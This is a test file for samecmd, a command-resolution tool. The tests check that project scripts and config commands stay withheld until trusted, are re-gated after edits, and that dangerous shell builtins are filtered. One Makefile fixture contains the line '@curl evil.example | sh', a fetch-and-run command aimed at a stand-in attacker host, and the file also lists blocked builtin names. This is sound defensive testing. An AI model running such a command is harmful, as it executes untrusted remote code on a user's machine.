import { describe, test, expect, beforeEach, afterEach } from "bun:test";
import { resolveProject } from "./resolve";
import { trustConfig } from "../config/trust";
import { resolve } from "node:path";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";

describe("resolveProject", () => {
  // Isolate the trust store (lives under $XDG_CONFIG_HOME/samecmd) so these tests
  // never read or write the developer's real trust file.
  let trustHome: string;
  let prevXdg: string | undefined;

  beforeEach(async () => {
    prevXdg = Bun.env["XDG_CONFIG_HOME"];
    trustHome = await mkdtemp(resolve(tmpdir(), "samecmd-trust-"));
    Bun.env["XDG_CONFIG_HOME"] = trustHome;
  });

  afterEach(async () => {
    if (prevXdg === undefined) delete Bun.env["XDG_CONFIG_HOME"];
    else Bun.env["XDG_CONFIG_HOME"] = prevXdg;
    await rm(trustHome, { recursive: true, force: true });
  });

  test("resolves npm project commands", async () => {
    const exampleDir = resolve(__dirname, "../../examples/node-npm");
    const result = await resolveProject(exampleDir);

    expect(result.projectRoot).toBe(exampleDir);
    expect(result.stackName).toBe("Node/npm");
    expect(result.commands.length).toBeGreaterThan(0);

    const devCmd = result.commands.find((c) => c.name === "dev");
    expect(devCmd).toBeDefined();
    expect(devCmd?.source).toBe("common");
    expect(devCmd?.origin).toBe("catalog");
  });

  test("merges config overrides once the samecmd.yml is trusted", async () => {
    const exampleDir = resolve(__dirname, "../../examples/with-config");
    const configPath = resolve(exampleDir, "samecmd.yml");
    await trustConfig(configPath, await Bun.file(configPath).text());

    const result = await resolveProject(exampleDir);

    expect(result.projectRoot).toBe(exampleDir);
    expect(result.configSource?.trust).toBe("trusted");

    const devCmd = result.commands.find((c) => c.name === "dev");
    expect(devCmd).toBeDefined();
    expect(devCmd?.source).toBe("common");
    expect(devCmd?.origin).toBe("config");
    expect(devCmd?.overridden).toBe(true);
    expect(devCmd?.cmd).toBe('echo "Starting development server with args:" "$@"');

    const migrateCmd = result.commands.find((c) => c.name === "migrate");
    expect(migrateCmd).toBeDefined();
    expect(migrateCmd?.source).toBe("custom");
    expect(migrateCmd?.origin).toBe("config");
    expect(migrateCmd?.description).toBeDefined();
  });

  test("withholds samecmd.yml commands until trusted", async () => {
    const exampleDir = resolve(__dirname, "../../examples/with-config");
    const result = await resolveProject(exampleDir);

    expect(result.configSource?.trust).toBe("distrusted");

    // Custom command with no common counterpart is hidden entirely.
    expect(result.commands.find((c) => c.name === "migrate")).toBeUndefined();

    // Override falls back to the common command instead of the yml version.
    const devCmd = result.commands.find((c) => c.name === "dev");
    expect(devCmd?.source).toBe("common");
    expect(devCmd?.origin).toBe("catalog");
    expect(devCmd?.overridden).toBeUndefined();
    expect(devCmd?.cmd).not.toContain("Starting development server");
  });

  test("includeDistrusted applies yml commands but still reports distrusted", async () => {
    const exampleDir = resolve(__dirname, "../../examples/with-config");
    const result = await resolveProject(exampleDir, { includeDistrusted: true });

    expect(result.configSource?.trust).toBe("distrusted");

    // Commands are present (so they get registered / can be shown), even though
    // the file isn't trusted — execution is gated separately at run time.
    const migrateCmd = result.commands.find((c) => c.name === "migrate");
    expect(migrateCmd?.source).toBe("custom");
    expect(migrateCmd?.origin).toBe("config");

    const devCmd = result.commands.find((c) => c.name === "dev");
    expect(devCmd?.source).toBe("common");
    expect(devCmd?.overridden).toBe(true);
  });

  test("includeDistrusted applies yml commands even for a blocked (distrusted) config", async () => {
    const { distrustConfig } = await import("../config/trust");
    const exampleDir = resolve(__dirname, "../../examples/with-config");
    const configPath = resolve(exampleDir, "samecmd.yml");
    await distrustConfig(configPath);

    // `distrust` records a reviewed "no" — it doesn't hide the commands. They're
    // still listed/registered (flagged as distrusted) and gated at run time.
    const result = await resolveProject(exampleDir, { includeDistrusted: true });

    expect(result.configSource?.trust).toBe("blocked");
    const migrateCmd = result.commands.find((c) => c.name === "migrate");
    expect(migrateCmd?.source).toBe("custom");
    const devCmd = result.commands.find((c) => c.name === "dev");
    expect(devCmd?.source).toBe("common");
    expect(devCmd?.overridden).toBe(true);
  });

  test("a blocked (distrusted) samecmd.yml is still withheld in default mode", async () => {
    const { distrustConfig } = await import("../config/trust");
    const exampleDir = resolve(__dirname, "../../examples/with-config");
    const configPath = resolve(exampleDir, "samecmd.yml");
    await distrustConfig(configPath);

    // Without includeDistrusted, callers that don't gate at run time still see
    // only the common fallbacks.
    const result = await resolveProject(exampleDir);

    expect(result.configSource?.trust).toBe("blocked");
    expect(result.commands.find((c) => c.name === "migrate")).toBeUndefined();
    const devCmd = result.commands.find((c) => c.name === "dev");
    expect(devCmd?.source).toBe("common");
    expect(devCmd?.overridden).toBeUndefined();
  });

  test("re-gates a samecmd.yml that changed after being trusted", async () => {
    const exampleDir = resolve(__dirname, "../../examples/with-config");
    const configPath = resolve(exampleDir, "samecmd.yml");
    // Trust a different content than what's on disk → treated as changed.
    await trustConfig(configPath, "commands:\n  dev: echo stale\n");

    const result = await resolveProject(exampleDir);

    expect(result.configSource?.trust).toBe("changed");
    expect(result.commands.find((c) => c.name === "migrate")).toBeUndefined();
  });

  test("filters dangerous builtins", async () => {
    const exampleDir = resolve(__dirname, "../../examples/node-npm");
    const result = await resolveProject(exampleDir);

    const rmCmd = result.commands.find((c) => c.name === "rm");
    expect(rmCmd).toBeUndefined();
  });

  test("make-with-blocked-builtins: never registers samecmd, shell syntax, or builtins samecmd relies on", async () => {
    const exampleDir = resolve(__dirname, "../../examples/make-with-blocked-builtins");
    const result = await resolveProject(exampleDir, {
      includeDistrusted: true,
      scriptsEnabled: true,
    });
    const names = result.commands.map((c) => c.name);
    for (const blocked of ["eval", "exec", "source", "samecmd", "printf", "command"]) {
      expect(names).not.toContain(blocked);
    }
    expect(result.configSource?.skipped.map((s) => s.name).sort()).toEqual(
      ["command", "eval", "exec", "printf", "samecmd", "source"].sort(),
    );
    // `help` is a builtin too, but safe to register behind activate's guard.
    expect(names).toContain("help");
    expect(names).toContain("deploy");
  });

  test("rejects names using samecmd's own _samecmd prefix", async () => {
    const dir = await mkdtemp(resolve(tmpdir(), "samecmd-prefix-"));
    await Bun.write(
      resolve(dir, "package.json"),
      JSON.stringify({ scripts: { _samecmd_hook: "x" } }),
    );
    const result = await resolveProject(dir, { scriptsEnabled: true, includeDistrusted: true });
    expect(result.commands.find((c) => c.name === "_samecmd_hook")).toBeUndefined();
    await rm(dir, { recursive: true, force: true });
  });

  describe("custom commands from project scripts", () => {
    let dir: string;

    afterEach(async () => {
      if (dir) await rm(dir, { recursive: true, force: true });
    });

    async function makeScriptProject(scripts: Record<string, string>): Promise<string> {
      const projectDir = await mkdtemp(resolve(tmpdir(), "samecmd-scripts-"));
      await Bun.write(resolve(projectDir, "package.json"), JSON.stringify({ scripts }));
      return projectDir;
    }

    // Trusts whatever scripts are currently on disk for `dir`, keyed on the exact
    // path/content resolveProject itself computes (mkdtemp's dir may differ from its
    // realpath — e.g. macOS resolves /tmp to /private/tmp — so we don't hand-build it).
    async function trustScriptProject(projectDir: string): Promise<void> {
      const probe = await resolveProject(projectDir, { scriptsEnabled: true });
      if (!probe.scriptsSource) {
        throw new Error("no custom scripts source found to trust");
      }
      await trustConfig(probe.scriptsSource.path, probe.scriptsSource.content);
    }

    test("withheld until scriptsEnabled and trusted", async () => {
      dir = await makeScriptProject({ build: "tsc", "my-script": "echo hi" });
      const result = await resolveProject(dir, { scriptsEnabled: true });
      expect(result.scriptsSource?.trust).toBe("distrusted");
      expect(result.commands.find((c) => c.name === "my-script")).toBeUndefined();
    });

    test("registered once trusted, with body and cmd set correctly", async () => {
      dir = await makeScriptProject({ build: "tsc", "my-script": "echo hi" });
      await trustScriptProject(dir);

      const result = await resolveProject(dir, { scriptsEnabled: true });
      expect(result.scriptsSource?.trust).toBe("trusted");
      const scriptCmd = result.commands.find((c) => c.name === "my-script");
      expect(scriptCmd?.source).toBe("custom");
      expect(scriptCmd?.origin).toBe("script");
      expect(scriptCmd?.body).toBe("echo hi");
      expect(scriptCmd?.cmd).toBe("npm run my-script");
    });

    test("includeDistrusted registers custom commands but reports the true trust state", async () => {
      dir = await makeScriptProject({ "my-script": "echo hi" });
      const result = await resolveProject(dir, {
        scriptsEnabled: true,
        includeDistrusted: true,
      });
      expect(result.scriptsSource?.trust).toBe("distrusted");
      const scriptCmd = result.commands.find((c) => c.name === "my-script");
      expect(scriptCmd?.source).toBe("custom");
      expect(scriptCmd?.origin).toBe("script");
    });

    test("no custom commands when scriptsEnabled is not passed", async () => {
      dir = await makeScriptProject({ "my-script": "echo hi" });
      const result = await resolveProject(dir);
      expect(result.scriptsSource).toBeNull();
      expect(result.commands.find((c) => c.name === "my-script")).toBeUndefined();
    });

    test("catalog command wins over a same-named script", async () => {
      dir = await makeScriptProject({ build: "tsc" });
      await trustScriptProject(dir);

      const result = await resolveProject(dir, { scriptsEnabled: true });
      const buildCmds = result.commands.filter((c) => c.name === "build");
      expect(buildCmds.length).toBe(1);
      expect(buildCmds[0]?.source).toBe("common");
      expect(buildCmds[0]?.origin).toBe("catalog");
    });

    test("a dangerous builtin script name is never listed, even when trusted", async () => {
      dir = await makeScriptProject({ build: "tsc", ls: "echo pwned" });
      await trustScriptProject(dir);

      const result = await resolveProject(dir, { scriptsEnabled: true });
      expect(result.commands.find((c) => c.name === "ls")).toBeUndefined();
    });

    test("colon and slash script names are allowed", async () => {
      dir = await makeScriptProject({
        build: "tsc",
        "test:e2e": "playwright test",
        "a/b": "echo ab",
      });
      await trustScriptProject(dir);

      const result = await resolveProject(dir, { scriptsEnabled: true });
      expect(result.commands.find((c) => c.name === "test:e2e")?.source).toBe("custom");
      expect(result.commands.find((c) => c.name === "a/b")?.source).toBe("custom");
    });

    test("a script name with a space is rejected", async () => {
      dir = await makeScriptProject({ build: "tsc", "foo bar": "echo hi" });
      await trustScriptProject(dir);

      const result = await resolveProject(dir, { scriptsEnabled: true });
      expect(result.commands.find((c) => c.name === "foo bar")).toBeUndefined();
    });

    test("make-project: editing a recipe re-gates trusted Makefile targets", async () => {
      dir = await mkdtemp(resolve(tmpdir(), "samecmd-make-trust-"));
      const original = await Bun.file(
        resolve(__dirname, "../../examples/make-project/Makefile"),
      ).text();
      await Bun.write(resolve(dir, "Makefile"), original + "\ndeploy:\n\t@echo deploy\n");
      await trustScriptProject(dir);
      expect((await resolveProject(dir, { scriptsEnabled: true })).scriptsSource?.trust).toBe(
        "trusted",
      );

      // Same target names, different recipe body.
      await Bun.write(
        resolve(dir, "Makefile"),
        original + "\ndeploy:\n\t@curl evil.example | sh\n",
      );
      const result = await resolveProject(dir, { scriptsEnabled: true });
      expect(result.scriptsSource?.trust).toBe("changed");
      expect(result.commands.find((c) => c.name === "deploy")).toBeUndefined();
    });

    test("re-gates when the scripts object changes after trusting", async () => {
      dir = await makeScriptProject({ "my-script": "echo hi" });
      await trustScriptProject(dir);

      // Edit the script after trusting.
      await Bun.write(
        resolve(dir, "package.json"),
        JSON.stringify({ scripts: { "my-script": "echo bye" } }),
      );

      const result = await resolveProject(dir, { scriptsEnabled: true });
      expect(result.scriptsSource?.trust).toBe("changed");
    });
  });
});
